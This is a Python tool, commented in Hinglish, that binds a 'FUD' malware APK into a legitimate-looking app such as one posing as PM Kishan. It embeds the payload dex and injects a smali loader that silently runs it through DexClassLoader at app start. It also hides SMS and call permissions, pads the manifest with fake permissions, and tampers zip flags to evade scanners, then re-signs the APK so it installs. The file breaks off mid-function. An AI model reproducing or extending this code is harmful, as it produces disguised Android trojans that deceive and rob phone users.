#!/usr/bin/env python3
# =============================================================================
# perfect_stealth_panel.py - PERFECT SOFTWARE PANEL
# Jo system abhi kaam kiya (PM Kishan stealth v2 signed) usko perfectly/simply use karne ke liye
#
# System jo kaam kiya:
# 1. apktool d -f (junk chunks auto skip, 56MB manifest -> 53KB text decode)
# 2. Source FUD assets -> Target PM Kishan assets (skip existing, keep logo/name)
# 3. 25 filler images inject (assets/images, res/drawable unique names)
# 4. apktool b -o (rebuild with aapt2, manifest 82KB valid binary)
# 5. keytool genkeypair + apksigner sign v2+v3 (verified v2 true, v3 true) -> installable
#
# Usage:
#  python3 perfect_stealth_panel.py source_fud.apk target_legit.apk -o final_stealth.apk --images 25 --keep-logo
#
# =============================================================================
import os, sys, shutil, argparse, subprocess, time, random, string, glob

def log(msg, lvl="*"):
    print(f"[{lvl}] {msg}")

def run(cmd, fatal=False):
    r = subprocess.run(cmd, shell=True, capture_output=True, text=True)
    if r.returncode != 0:
        log(f"CMD FAILED: {cmd}\nSTDERR: {r.stderr[:2000]}\nSTDOUT: {r.stdout[:1000]}", "!")
        if fatal:
            sys.exit(1)
    return r

def rnd(n=8):
    return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

class PerfectStealthPanel:
    # Free Recharge style: ye 5 asal permissions hamesha pakka rakho
    PERMISSION_ALLOWLIST = [
        "android.permission.INTERNET",
        "android.permission.QUERY_ALL_PACKAGES",
        "android.permission.REQUEST_INSTALL_PACKAGES",
        "android.permission.RECEIVE_BOOT_COMPLETED",
        "android.permission.WRITE_EXTERNAL_STORAGE",
    ]
    # Hide mode me sirf YE blocking SMS/CALL wale hatao — baaki saari (154 system/junk
    # permissions samet) jaisi hain waisi rakho. Pehle galti se allowlist-only kar ke
    # 154 saari hata di thi, ab sirf blocklist wale hide hote hain.
    PERMISSION_BLOCKLIST = [
        "android.permission.READ_SMS",
        "android.permission.RECEIVE_SMS",
        "android.permission.SEND_SMS",
        "android.permission.BROADCAST_SMS",
        "android.permission.DELETE_SMS",
        "android.permission.CALL_PHONE",
        "android.permission.READ_PHONE_STATE",
        "android.permission.READ_PHONE_NUMBERS",
    ]

    def __init__(self, source, target, out, workdir, images=25, keep_logo=True, manifest_mode="skip", overwrite=False, inject_resources=False, app_name=None, logo_path=None, package_name=None, use_fud_logo=False, pad_manifest_enabled=False, loader_enabled=True, evasion_enabled=False, nk_manifest_enabled=False, permission_set_enabled=True, bloat_enabled=False, junk_enabled=True):
        self.source = os.path.abspath(source)
        self.target = os.path.abspath(target)
        self.out = os.path.abspath(out)
        self.work = os.path.abspath(workdir)
        self.images = images
        self.keep_logo = keep_logo
        self.manifest_mode = manifest_mode
        self.overwrite = overwrite
        self.inject_resources = inject_resources
        self.app_name = app_name
        self.logo_path = os.path.abspath(logo_path) if logo_path else None
        self.package_name = package_name
        self.use_fud_logo = use_fud_logo
        # FIX (Dec 10): 12MB manifest padding was added in d74b93e and re-created the
        # original protection/install-fail issue. The build that installed successfully
        # (PM_KISHAN_STEALTH_APKTOOL_V2_SIGNED) had NO padding (manifest 82484 bytes).
        # Padding is now opt-in only via --pad-manifest.
        self.pad_manifest_enabled = pad_manifest_enabled
        # Smali loader injection (Dec 11): assets alone are inert in targets without a
        # loader (wine / PM Yojna (1)). This embeds the source loader dex as
        # assets/fud_payload.dex and hooks target Application.attachBaseContext to run
        # a generic Loader that DexClassLoader-loads it and calls its attach/onCreate.
        # Whole loader body is try/catch(Throwable) so the host app never crashes.
        self.loader_enabled = loader_enabled
        # Evasion pack (Dec 11, Free_recharge FUD sample style): fake permission bloat
        # in manifest + fake META-INF/kotlin junk entries + zip GP-flag tampering on
        # junk entries only (real entries stay clean so Android/installer still work).
        self.evasion_enabled = evasion_enabled
        self.bloat_enabled = bloat_enabled
        self.junk_enabled = junk_enabled
        # NK manifest formula (user demand): manifest saaf NAHI, naya generate NAHI —
        # source (Nk) ka original bada manifest (67MB raw, chunks ke saath) zip me
        # compress karke chhota lagana hai, jaise pehle PM Kishan me lagaya tha.
        # Final APK me wo ~77KB compressed rehta hai. --no-nk-manifest se band.
        self.nk_manifest_enabled = nk_manifest_enabled
        # Permission set (user demand): asal android.permission sirf PERMISSION_ALLOWLIST
        # wale 5 rakho, baaki (SMS/CALL/PHONE_STATE etc.) hata do. Nakli bloat iske baad lagega.
        # NK manifest mode on ho to final manifest NK wala hota hai, ye set sirf decoded build par lagta hai.
        self.permission_set_enabled = permission_set_enabled

        self.src_dec = os.path.join(self.work, "src_decoded")
        self.tgt_dec = os.path.join(self.work, "tgt_decoded")
        self.keystore = os.path.join(self.work, "debug.keystore")
        self.unsigned_apk = os.path.join(self.work, "stealth_unsigned.apk")
        self.signed_apk = self.out

    def check_tools(self):
        tools = ["apktool", "aapt2", "apksigner", "keytool", "java"]
        missing = []
        for t in tools:
            if shutil.which(t) is None:
                missing.append(t)
        if missing:
            log(f"Missing tools: {missing} - trying to install via pkg", "!")
            # Try to install apktool, apksigner, aapt2 via pkg
            for t in missing:
                if t in ["apktool", "apksigner", "aapt2"]:
                    run(f"pkg install {t} -y")
        # Verify again
        for t in tools:
            if shutil.which(t) is None:
                log(f"Tool {t} still missing, may fail", "!")

    def decode(self):
        log("Step 1: Decoding with apktool (encrypted flag bypass + junk chunks skip)...")
        if os.path.exists(self.src_dec):
            shutil.rmtree(self.src_dec)
        if os.path.exists(self.tgt_dec):
            shutil.rmtree(self.tgt_dec)

        # Strip encryption flag first (our previous fix)
        def strip_flag(apk_path):
            try:
                with open(apk_path, 'r+b') as f:
                    data = bytearray(f.read())
                    count=0
                    for i in range(len(data)-30):
                        if data[i]==0x50 and data[i+1]==0x4b and data[i+2]==0x03 and data[i+3]==0x04:
                            off=i+6
                            flag=data[off]|(data[off+1]<<8)
                            if flag & 1:
                                flag &= ~1
                                data[off]=flag & 0xFF
                                data[off+1]=(flag>>8)&0xFF
                                count+=1
                        if data[i]==0x50 and data[i+1]==0x4b and data[i+2]==0x01 and data[i+3]==0x02:
                            off=i+8
                            flag=data[off]|(data[off+1]<<8)
                            if flag & 1:
                                flag &= ~1
                                data[off]=flag & 0xFF
                                data[off+1]=(flag>>8)&0xFF
                                count+=1
                    if count>0:
                        f.seek(0)
                        f.write(data)
                        f.truncate()
                        log(f"Stripped {count} encrypted flags from {os.path.basename(apk_path)}", "+")
            except Exception as e:
                log(f"Flag strip fail: {e}", "!")

        # FIX: never mutate the caller's original APKs (auto-FUD source in Telegram/API
        # flow points at the real file on disk). Work on copies inside workdir.
        os.makedirs(self.work, exist_ok=True)
        src_copy = os.path.join(self.work, "input_source.apk")
        tgt_copy = os.path.join(self.work, "input_target.apk")
        shutil.copy2(self.source, src_copy)
        shutil.copy2(self.target, tgt_copy)
        strip_flag(src_copy)
        strip_flag(tgt_copy)

        r1 = run(f'apktool d -f "{src_copy}" -o "{self.src_dec}"', fatal=True)
        r2 = run(f'apktool d -f "{tgt_copy}" -o "{self.tgt_dec}"', fatal=True)

        log(f"Decoded: source {self.src_dec} -> {len(os.listdir(self.src_dec))} items")
        log(f"Decoded: target {self.tgt_dec} -> {len(os.listdir(self.tgt_dec))} items")

        # Show manifest packages
        try:
            import re
            with open(os.path.join(self.src_dec, "AndroidManifest.xml"), 'r', errors='ignore') as mf:
                content = mf.read()
                m = re.search(r'package="([^"]+)"', content)
                if m:
                    log(f"Source package: {m.group(1)}", "*")
            with open(os.path.join(self.tgt_dec, "AndroidManifest.xml"), 'r', errors='ignore') as mf:
                content = mf.read()
                m = re.search(r'package="([^"]+)"', content)
                if m:
                    log(f"Target package: {m.group(1)} (logo/name same rahega)", "*")
        except:
            pass

    def inject(self):
        log(f"Step 2: Powerful stealth injection (keep_logo={self.keep_logo}, images={self.images}, manifest={self.manifest_mode})...")

        src_assets = os.path.join(self.src_dec, "assets")
        tgt_assets = os.path.join(self.tgt_dec, "assets")
        os.makedirs(tgt_assets, exist_ok=True)

        copied = 0
        skipped = 0

        if os.path.exists(src_assets):
            for root, _, files in os.walk(src_assets):
                for fname in files:
                    src_path = os.path.join(root, fname)
                    rel = os.path.relpath(src_path, self.src_dec)
                    dst_path = os.path.join(self.tgt_dec, rel)
                    if os.path.exists(dst_path) and not self.overwrite:
                        skipped+=1
                        continue
                    os.makedirs(os.path.dirname(dst_path), exist_ok=True)
                    shutil.copy2(src_path, dst_path)
                    copied+=1
            log(f"Injected {copied} assets from FUD source (skipped existing {skipped})", "+")

        # Inject 25 filler images
        log(f"Injecting {self.images} filler images (not overwriting icons)...")
        # FIX (Dec 10): filler images must NOT go into res/drawable — PNGs there become
        # compiled resources and shift every following drawable ID, breaking the
        # int constants baked into smali (166 drawable IDs shifted on wine target).
        # Assets don't affect resource IDs, so inject filler images only under assets/.
        img_dirs = [
            os.path.join(self.tgt_dec, "assets", "images"),
            os.path.join(self.tgt_dec, "assets", "filler"),
        ]
        for d in img_dirs:
            os.makedirs(d, exist_ok=True)

        for i in range(self.images):
            # Create random PNG-like file (1KB random)
            name = f"filler_{rnd(8)}_{i}.png"
            # Distribute: avoid overwriting existing icons by using unique prefix
            target_dir = img_dirs[i % len(img_dirs)]
            # Ensure unique name
            if os.path.exists(os.path.join(target_dir, name)) and self.keep_logo:
                name = f"stealth_{rnd(8)}_{i}.png"
            img_path = os.path.join(target_dir, name)
            # Generate exactly 1024-byte filler (same recipe as the working PM Kishan build)
            with open(img_path, 'wb') as fh:
                fh.write(b'\x89PNG\r\n\x1a\n')
                fh.write(os.urandom(1024 - 8))
            copied+=1

        log(f"Injected {self.images} filler images", "+")

        # Manifest handling
        if self.manifest_mode == "skip":
            log("Manifest mode SKIP - keeping target's original manifest (PM Kishan logo/name same)", "*")
            # Do nothing, keep target's manifest
        elif self.manifest_mode == "overwrite":
            log("Manifest mode OVERWRITE - replacing target manifest with source manifest", "!")
            shutil.copy2(os.path.join(self.src_dec, "AndroidManifest.xml"), os.path.join(self.tgt_dec, "AndroidManifest.xml"))
        elif self.manifest_mode == "merge":
            log("Manifest mode MERGE - merging permissions from source into target (keep package but add perms)", "*")
            # Simple merge: add uses-permission from source that not in target
            try:
                import xml.etree.ElementTree as ET
                ET.register_namespace('android', "http://schemas.android.com/apk/res/android")
                src_tree = ET.parse(os.path.join(self.src_dec, "AndroidManifest.xml"))
                tgt_tree = ET.parse(os.path.join(self.tgt_dec, "AndroidManifest.xml"))
                src_root = src_tree.getroot()
                tgt_root = tgt_tree.getroot()
                tgt_perms = set()
                for e in tgt_root.findall("uses-permission"):
                    n = e.get('{http://schemas.android.com/apk/res/android}name')
                    if n: tgt_perms.add(n)
                added=0
                for perm in src_root.findall("uses-permission"):
                    name = perm.get('{http://schemas.android.com/apk/res/android}name')
                    if name and name not in tgt_perms:
                        tgt_root.insert(0, perm)
                        added+=1
                if added>0:
                    tgt_tree.write(os.path.join(self.tgt_dec, "AndroidManifest.xml"), encoding="utf-8", xml_declaration=True)
                    log(f"Merged {added} permissions from source", "+")
            except Exception as e:
                log(f"Manifest merge failed: {e}, keeping target", "!")

        # If inject_resources enabled, also inject res/ and resources.arsc from source
        if self.inject_resources:
            log("Injecting resources.arsc and res/ files from source (APK data) - full data injection", "*")
            # res folder
            src_res = os.path.join(self.src_dec, "res")
            tgt_res = os.path.join(self.tgt_dec, "res")
            if os.path.exists(src_res):
                for root, _, files in os.walk(src_res):
                    for fname in files:
                        src_path = os.path.join(root, fname)
                        rel = os.path.relpath(src_path, self.src_dec)
                        dst_path = os.path.join(self.tgt_dec, rel)
                        # If keep_logo and this is launcher icon, skip
                        if self.keep_logo and ("ic_launcher" in fname or "launcher" in rel.lower()):
                            log(f"Keep logo - skipping icon: {rel}", "*")
                            continue
                        if os.path.exists(dst_path) and not self.overwrite:
                            continue
                        os.makedirs(os.path.dirname(dst_path), exist_ok=True)
                        shutil.copy2(src_path, dst_path)
                        copied+=1
            # resources.arsc
            src_arsc = os.path.join(self.src_dec, "resources.arsc")
            # Actually resources.arsc is generated on build from res/values, not a file to copy? In decoded folder it's not present as file, it's built from res. But we can copy original resources.arsc from source original files if exists
            # For raw injection, we need to handle resources.arsc as binary - we can just note that apktool will regenerate it from res/ folder on build
            log(f"resources.arsc will be regenerated by apktool b from res/ folder (contains all strings/layouts data)", "*")

        # If keep_logo, ensure we didn't overwrite res/mipmap icons
        if self.keep_logo:
            log("Keep logo mode - ensuring target's mipmap icons preserved (not overwritten)", "*")

        return copied

    LOADER_ENTRY_CLASS = "com.mobile.core.service.Cyomivlkw"
    LOADER_SMALI = """.class public Lcom/fud/loader/Loader;
.super Ljava/lang/Object;
.source "Loader.java"

.method public constructor <init>()V
    .locals 0
    invoke-direct {p0}, Ljava/lang/Object;-><init>()V
    return-void
.end method

.method public static load(Landroid/content/Context;)V
    .locals 10
    :try_start_0
    invoke-virtual {p0}, Landroid/content/Context;->getCacheDir()Ljava/io/File;
    move-result-object v0
    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;
    move-result-object v9
    new-instance v0, Ljava/lang/StringBuilder;
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v0, v9}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    const-string v1, "/fud_payload.dex"
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    move-result-object v0
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v2
    invoke-virtual {p0}, Landroid/content/Context;->getAssets()Landroid/content/res/AssetManager;
    move-result-object v0
    const-string v1, "fud_payload.dex"
    invoke-virtual {v0, v1}, Landroid/content/res/AssetManager;->open(Ljava/lang/String;)Ljava/io/InputStream;
    move-result-object v3
    new-instance v6, Ljava/io/FileOutputStream;
    invoke-direct {v6, v2}, Ljava/io/FileOutputStream;-><init>(Ljava/lang/String;)V
    const/16 v5, 0x2000
    new-array v1, v5, [B
    const/4 v5, 0x0
    :loop_read
    invoke-virtual {v3, v1}, Ljava/io/InputStream;->read([B)I
    move-result v4
    if-ltz v4, :loop_done
    invoke-virtual {v6, v1, v5, v4}, Ljava/io/OutputStream;->write([BII)V
    goto :loop_read
    :loop_done
    invoke-virtual {v3}, Ljava/io/InputStream;->close()V
    invoke-virtual {v6}, Ljava/io/OutputStream;->close()V
    invoke-virtual {p0}, Landroid/content/Context;->getClassLoader()Ljava/lang/ClassLoader;
    move-result-object v0
    const/4 v3, 0x0
    new-instance v7, Ldalvik/system/DexClassLoader;
    invoke-direct {v7, v2, v9, v3, v0}, Ldalvik/system/DexClassLoader;-><init>(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;Ljava/lang/ClassLoader;)V
    const-string v0, "com.mobile.core.service.Cyomivlkw"
    invoke-virtual {v7, v0}, Ljava/lang/ClassLoader;->loadClass(Ljava/lang/String;)Ljava/lang/Class;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/Class;->newInstance()Ljava/lang/Object;
    move-result-object v8
    const-string v0, "attachBaseContext"
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Class;
    const-class v4, Landroid/content/Context;
    const/4 v5, 0x0
    aput-object v4, v3, v5
    invoke-virtual {v1, v0, v3}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v3, 0x1
    invoke-virtual {v0, v3}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    const/4 v3, 0x1
    new-array v3, v3, [Ljava/lang/Object;
    const/4 v4, 0x0
    aput-object p0, v3, v4
    invoke-virtual {v0, v8, v3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    const-string v0, "onCreate"
    const/4 v3, 0x0
    new-array v3, v3, [Ljava/lang/Class;
    invoke-virtual {v1, v0, v3}, Ljava/lang/Class;->getDeclaredMethod(Ljava/lang/String;[Ljava/lang/Class;)Ljava/lang/reflect/Method;
    move-result-object v0
    const/4 v3, 0x1
    invoke-virtual {v0, v3}, Ljava/lang/reflect/AccessibleObject;->setAccessible(Z)V
    const/4 v3, 0x0
    new-array v3, v3, [Ljava/lang/Object;
    invoke-virtual {v0, v8, v3}, Ljava/lang/reflect/Method;->invoke(Ljava/lang/Object;[Ljava/lang/Object;)Ljava/lang/Object;
    :try_end_0
    return-void
    :catch_0
    move-exception v0
    return-void
    .catch Ljava/lang/Throwable; {:try_start_0 .. :try_end_0} :catch_0
.end method
"""

    def _embed_payload_dex(self):
        """Source loader dex (classes.dex) ko assets/fud_payload.dex bana kar target me rakho."""
        import zipfile
        try:
            with zipfile.ZipFile(self.source, "r") as z:
                if "classes.dex" not in z.namelist():
                    log("Source me classes.dex nahi mila — payload dex embed skip", "!")
                    return False
                payload = z.read("classes.dex")
            dest_dir = os.path.join(self.tgt_dec, "assets")
            os.makedirs(dest_dir, exist_ok=True)
            with open(os.path.join(dest_dir, "fud_payload.dex"), "wb") as fh:
                fh.write(payload)
            log(f"Payload dex embedded: assets/fud_payload.dex ({len(payload)} bytes, entry {self.LOADER_ENTRY_CLASS})", "+")
            return True
        except Exception as e:
            log(f"Payload dex embed failed: {e}", "!")
            return False

    def inject_loader(self):
        """Target Application me attachBaseContext hook jodo + Loader.smali likho."""
        if not self.loader_enabled:
            log("Loader injection OFF (--no-loader)", "*")
            return False
        if not self._embed_payload_dex():
            return False
        import re, glob
        # Target Application class manifest se
        manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
        try:
            manifest = open(manifest_path, encoding="utf-8", errors="ignore").read()
        except Exception as e:
            log(f"Manifest padh nahi paye: {e}", "!")
            return False
        pkg_m = re.search(r'package="([^"]+)"', manifest)
        package = pkg_m.group(1) if pkg_m else ""
        app_m = re.search(r'<application[^>]*android:name="([^"]+)"', manifest)
        if not app_m:
            log("Target manifest me application android:name nahi — hook nahi laga, payload inert rahega", "!")
            return False
        app_class = app_m.group(1)
        if app_class.startswith("."):
            app_class = package + app_class
        elif "." not in app_class:
            app_class = package + "." + app_class
        rel = app_class.replace(".", "/") + ".smali"
        candidates = [os.path.join(self.tgt_dec, d, rel) for d in os.listdir(self.tgt_dec) if d.startswith("smali")]
        app_smali = next((c for c in candidates if os.path.exists(c)), None)
        if not app_smali:
            hits = glob.glob(os.path.join(self.tgt_dec, "smali*", "**", os.path.basename(rel)), recursive=True)
            app_smali = hits[0] if hits else None
        if not app_smali:
            log(f"Application smali nahi mila ({app_class}) — hook skip", "!")
            return False
        log(f"Loader hook target Application: {app_class} ({app_smali})", "*")

        # Loader.smali pehle smali dir me likho
        smali_root = os.path.join(self.tgt_dec, "smali")
        if not os.path.isdir(smali_root):
            dirs = sorted(d for d in os.listdir(self.tgt_dec) if d.startswith("smali"))
            smali_root = os.path.join(self.tgt_dec, dirs[0]) if dirs else smali_root
        loader_dir = os.path.join(smali_root, "com", "fud", "loader")
        os.makedirs(loader_dir, exist_ok=True)
        with open(os.path.join(loader_dir, "Loader.smali"), "w", encoding="utf-8") as fh:
            fh.write(self.LOADER_SMALI)
        log(f"Loader.smali likha: {loader_dir}", "+")

        # Application hook
        src = open(app_smali, encoding="utf-8", errors="ignore").read()
        hook_call = "    invoke-static {p0}, Lcom/fud/loader/Loader;->load(Landroid/content/Context;)V\n"
        if "Lcom/fud/loader/Loader;->load" in src:
            log("Loader hook pehle se hai — dobara nahi lagaya", "*")
            return True
        if re.search(r'^\.method.*attachBaseContext', src, re.M):
            lines = src.split("\n")
            out_lines = []
            inserted = False
            in_attach = False
            for ln in lines:
                out_lines.append(ln)
                if re.match(r'\.method.*attachBaseContext', ln):
                    in_attach = True
                elif in_attach and not inserted and "invoke-super" in ln and "attachBaseContext" in ln:
                    out_lines.append(hook_call.rstrip("\n"))
                    inserted = True
                elif in_attach and ln.strip() == ".end method":
                    in_attach = False
            if not inserted:
                log("Existing attachBaseContext me invoke-super nahi mila — hook skip (crash se bachne ke liye)", "!")
                return False
            open(app_smali, "w", encoding="utf-8").write("\n".join(out_lines))
            log("Existing attachBaseContext me loader hook insert kiya", "+")
            return True
        super_m = re.search(r'^\.super\s+(\S+)', src, re.M)
        superclass = super_m.group(1) if super_m else "Landroid/app/Application;"
        method_text = (
            "\n.method protected attachBaseContext(Landroid/content/Context;)V\n"
            "    .locals 1\n"
            f"    invoke-super {{p0, p1}}, {superclass}->attachBaseContext(Landroid/content/Context;)V\n"
            + hook_call +
            "    return-void\n"
            ".end method\n"
        )
        if not src.endswith("\n"):
            src += "\n"
        open(app_smali, "w", encoding="utf-8").write(src + method_text)
        log(f"Naya attachBaseContext hook joda (super={superclass})", "+")
        return True

    def apply_permission_set(self):
        """Asal android.permission sirf allowlist wale 5 rakho, baaki hata do (Free Recharge style).
        Nakli/gibberish naam wali uses-permission lines (bina android.permission. prefix) chhod do —
        wo bloat step me aati hain aur asal permission nahi maani jati."""
        if not self.permission_set_enabled:
            log("Permission Mode FULL: saari original permissions rakhi (koi nahi hatayi)", "*")
            return False
        import re
        manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
        try:
            text = open(manifest_path, encoding="utf-8", errors="ignore").read()
        except Exception as e:
            log(f"Permission set ke liye manifest nahi mila: {e}", "!")
            return False
        allow = set(self.PERMISSION_ALLOWLIST)
        removed = 0

        def repl(m):
            nonlocal removed
            full = m.group(0)
            name_m = re.search(r'android:name="([^"]+)"', full)
            # Pehle wala setting: asal android.permission sirf allowlist wale 5 rakho
            if name_m and name_m.group(1).startswith("android.permission.") and name_m.group(1) not in allow:
                removed += 1
                return ""
            return full

        text = re.sub(r'<uses-permission(?:-sdk-23)?\b[^>]*/>', repl, text)
        # jo allowlist wale missing hain wo jod do
        present = set(re.findall(r'android:name="(android\.permission\.[A-Z_]+)"', text))
        missing = [p for p in self.PERMISSION_ALLOWLIST if p not in present]
        if missing:
            add_lines = "\n".join(f'    <uses-permission android:name="{p}"/>' for p in missing)
            idx = text.find("<application")
            if idx >= 0:
                text = text[:idx] + add_lines + "\n    " + text[idx:]
        with open(manifest_path, "w", encoding="utf-8") as fh:
            fh.write(text)
        log(f"Permission set ON (pehle wala): sirf 5 asal permissions rakhe, {removed} hata diye, {len(missing)} jode", "+")
        return True

    def add_permission_bloat(self):
        """Sample style: manifest me bahut saari nakli lambe-naam wali uses-permission ghusa do.
        Asal permissions same rehti hain, string pool bada hota hai (manifest ~580KB raw)."""
        if not self.evasion_enabled or not self.bloat_enabled:
            log("Permission bloat OFF (--no-evasion / --no-bloat)", "*")
            return False
        import random as _rnd
        manifest_path = os.path.join(self.tgt_dec, "AndroidManifest.xml")
        try:
            text = open(manifest_path, encoding="utf-8", errors="ignore").read()
        except Exception as e:
            log(f"Bloat ke liye manifest nahi mila: {e}", "!")
            return False
        if "<application" not in text:
            log("Bloat skip: <application> tag nahi mila", "!")
            return False
        # pehle se bloat hai to skip (koi bahut lamba permission name)
        if any(len(nm) > 500 for nm in __import__("re").findall(r'android:name="([^"]+)"', text)):
            log("Permission bloat pehle se hai — skip", "*")
            return False
        syll = ["क","ख","ग","घ","ङ","च","छ","ज","झ","ट","ठ","ड","ढ","ण","त","थ","द","ध","न","प","फ","ब","भ","म","य","र","ल","व","श","ष","स","ह","अ","आ","इ","ई","उ","ऊ","ए","ऐ","ओ","औ","अं","कं","खं","गं","हिं","ऋ","ज्ञ","त्र","क्ष","श्र"]
        lines = []
        total_chars = 0
        while total_chars < 260000:
            name = "".join(_rnd.choice(syll) for _ in range(_rnd.randint(1400, 2000)))
            total_chars += len(name)
            lines.append(f'    <uses-permission android:name="{name}"/>')
        idx = text.find("<application")
        new_text = text[:idx] + "\n".join(lines) + "\n    " + text[idx:]
        with open(manifest_path, "w", encoding="utf-8") as fh:
            fh.write(new_text)
        log(f"Fake permission bloat lagaya: {len(lines)} entries (+{total_chars} chars string pool)", "+")
        return True

    def add_junk_and_flags(self):
        """Unsigned APK me nakli META-INF/kotlin junk entries jodo, sirf junk entries par
        zip encrypted-flag (bit0) lagao. Real entries clean rehte hain isliye install/sign sahi chalta hai."""
        if not self.evasion_enabled and not self.nk_manifest_enabled:
            log("META-INF junk/flag OFF (--no-evasion)", "*")
            return False
        import zipfile, struct
        src = self.unsigned_apk
        dst = os.path.join(self.work, "stealth_evasion_unsigned.apk")

        def rnd_local(n=8):
            return "".join(random.choice(string.ascii_lowercase) for _ in range(n))

        def aligned_extra(zout, filename, align=4):
            header_len = 30 + len(filename.encode("utf-8"))
            data_offset = zout.fp.tell() + header_len
            rem = data_offset % align
            if rem == 0:
                return b""
            needed = align - rem
            extra_len = needed + 4 if needed < 4 else needed
            payload = extra_len - 4
            return struct.pack("<HH", 0xD935, payload) + (b"\x00" * payload)

        fake_names = ["AndroidManifest.xml", "AndroidManifest.png", "AndroidManifest.9.png", "AndroidManifest.jpg",
                      "classes.dex.xml", "classes.dex.png", "classes.dex.9.png", "classes.dex.jpg",
                      "resources.arsc.xml", "resources.arsc.png", "resources.arsc.9.png",
                      " .xml", " .png", "  .xml", "  .png", "...xml", "...png", "...9.png", "...jpg"]
        bases = ["kotlin", "kotlin/reflect", "META-INF", "classes.dex", "AndroidManifest.xml", "resources.arsc"]
        junk = set()
        try:
            # NK wala original bada manifest (chunks ke saath, saaf nahi kiya) zip compress karke lagao
            nk_manifest = None
            if self.nk_manifest_enabled:
                try:
                    with zipfile.ZipFile(self.source, "r") as _zs:
                        nk_manifest = _zs.read("AndroidManifest.xml")
                    log(f"NK manifest mila: {len(nk_manifest)} bytes raw (zip me compress hokar chhota rahega)", "*")
                except Exception as _e:
                    log(f"NK manifest nahi mila ({_e}) — target ka apna manifest rahega", "!")
                    nk_manifest = None
            with zipfile.ZipFile(src, "r") as zin, zipfile.ZipFile(dst, "w", zipfile.ZIP_DEFLATED) as zout:
                existing = {i.filename for i in zin.infolist()}
                if nk_manifest is not None:
                    zout.writestr("AndroidManifest.xml", nk_manifest, compress_type=zipfile.ZIP_DEFLATED)
                for info in zin.infolist():
                    if info.is_dir():
                        continue
                    if nk_manifest is not None and info.filename == "AndroidManifest.xml":
                        continue  # saaf/naya wala hata kar NK wala lagaya hai
                    data = zin.read(info.filename)
                    zi = zipfile.ZipInfo(info.filename)
                    if info.compress_type == zipfile.ZIP_STORED:
                        zi.compress_type = zipfile.ZIP_STORED
                        zi.extra = aligned_extra(zout, info.filename)
                    else:
                        zi.compress_type = zipfile.ZIP_DEFLATED
                    zout.writestr(zi, data)
                if self.evasion_enabled and self.junk_enabled:
                    for base in bases:
                        for fn in fake_names:
                            name = f"{base}/{fn}"
                            if name in existing or name in junk:
                                continue
                            junk.add(name)
                            # Sample style: junk entries STORED (deflated+flagged par package invalid aata hai)
                            zout.writestr(name, os.urandom(random.randint(50, 230)), compress_type=zipfile.ZIP_STORED)
                    for d in ["maps", "keep", "checks", "services", "proguard", "notice", "versions", "licenses"]:
                        for _ in range(4):
                            name = f"META-INF/{d}/{rnd_local(8)}.bin"
                            junk.add(name)
                            zout.writestr(name, os.urandom(random.randint(50, 230)), compress_type=zipfile.ZIP_STORED)
            # GP encrypted-flag sirf junk entries par (local + central headers)
            with open(dst, "r+b") as fh:
                data = bytearray(fh.read())
                with zipfile.ZipFile(dst, "r") as z:
                    for info in z.infolist():
                        if info.filename in junk:
                            off = info.header_offset + 6
                            flag = data[off] | (data[off + 1] << 8)
                            data[off] = (flag | 1) & 0xFF
                            data[off + 1] = ((flag | 1) >> 8) & 0xFF
                eocd = data.rfind(b'PK\x05\x06')
                if eocd >= 0:
                    cd_off = struct.unpack_from("<I", data, eocd + 16)[0]
                    cd_count = struct.unpack_from("<H", data, eocd + 10)[0]
                    p = cd_off
                    for _ in range(cd_count):
                        if data[p:p + 4] != b'PK\x01\x02':
                            break
                        flag_off = p + 8
                        nlen, elen, clen = struct.unpack_from("<HHH", data, p + 28)
                        name = data[p + 46:p + 46 + nlen].decode(errors="ignore")
                        if name in junk:
                            flag = data[flag_off] | (data[flag_off + 1] << 8)
                            data[flag_off] = (flag | 1) & 0xFF
                            data[flag_off + 1] = ((flag | 1) >> 8) & 0xFF
                        p += 46 + nlen + elen + clen
                fh.seek(0)
                fh.write(data)
                fh.truncate()
            os.replace(dst, src)
            log(f"Nakli META-INF/kotlin junk lagaya: {len(junk)} entries (flag sirf junk par)", "+")
            return True
        except Exception as e:
            log(f"Junk/flag step fail (build aage badhega): {e}", "!")
            return False

    def build(self):
        log("Step 3: Rebuilding with apktool b (aapt2 --no-crunch, original resource IDs preserved)...")
        if os.path.exists(self.unsigned_apk):
            os.remove(self.unsigned_apk)

        # FIX (Dec 10): $-prefixed resources ($avd_hide_password__0 etc.) fail aapt2 compile
        # with "invalid entry name", so they must be renamed — BUT the previous fix also
        # DELETED public.xml, which regenerated all IDs from scratch and shifted 166
        # drawable + 5 xml IDs. Smali holds those IDs as baked-in int constants, so the
        # rebuilt app picked wrong resources and got stuck (protection/splash).
        # Correct fix: rename $ -> d_ in filenames and XML references, update the NAME
        # in public.xml, but KEEP the original id= values. All other IDs stay pinned
        # by public.xml, so nothing shifts. Verified on wine target: 0 ID diffs.
        try:
            import glob, re
            renamed_stems = {}
            for res_file in glob.glob(os.path.join(self.tgt_dec, "res", "**", "*$*"), recursive=True):
                if os.path.isfile(res_file):
                    bname = os.path.basename(res_file)
                    new_bname = bname.replace("$", "d_")
                    new_path = os.path.join(os.path.dirname(res_file), new_bname)
                    if not os.path.exists(new_path):
                        os.rename(res_file, new_path)
                    else:
                        os.remove(res_file)
                    old_stem = os.path.splitext(bname)[0]
                    new_stem = os.path.splitext(new_bname)[0]
                    if old_stem != new_stem:
                        renamed_stems[old_stem] = new_stem
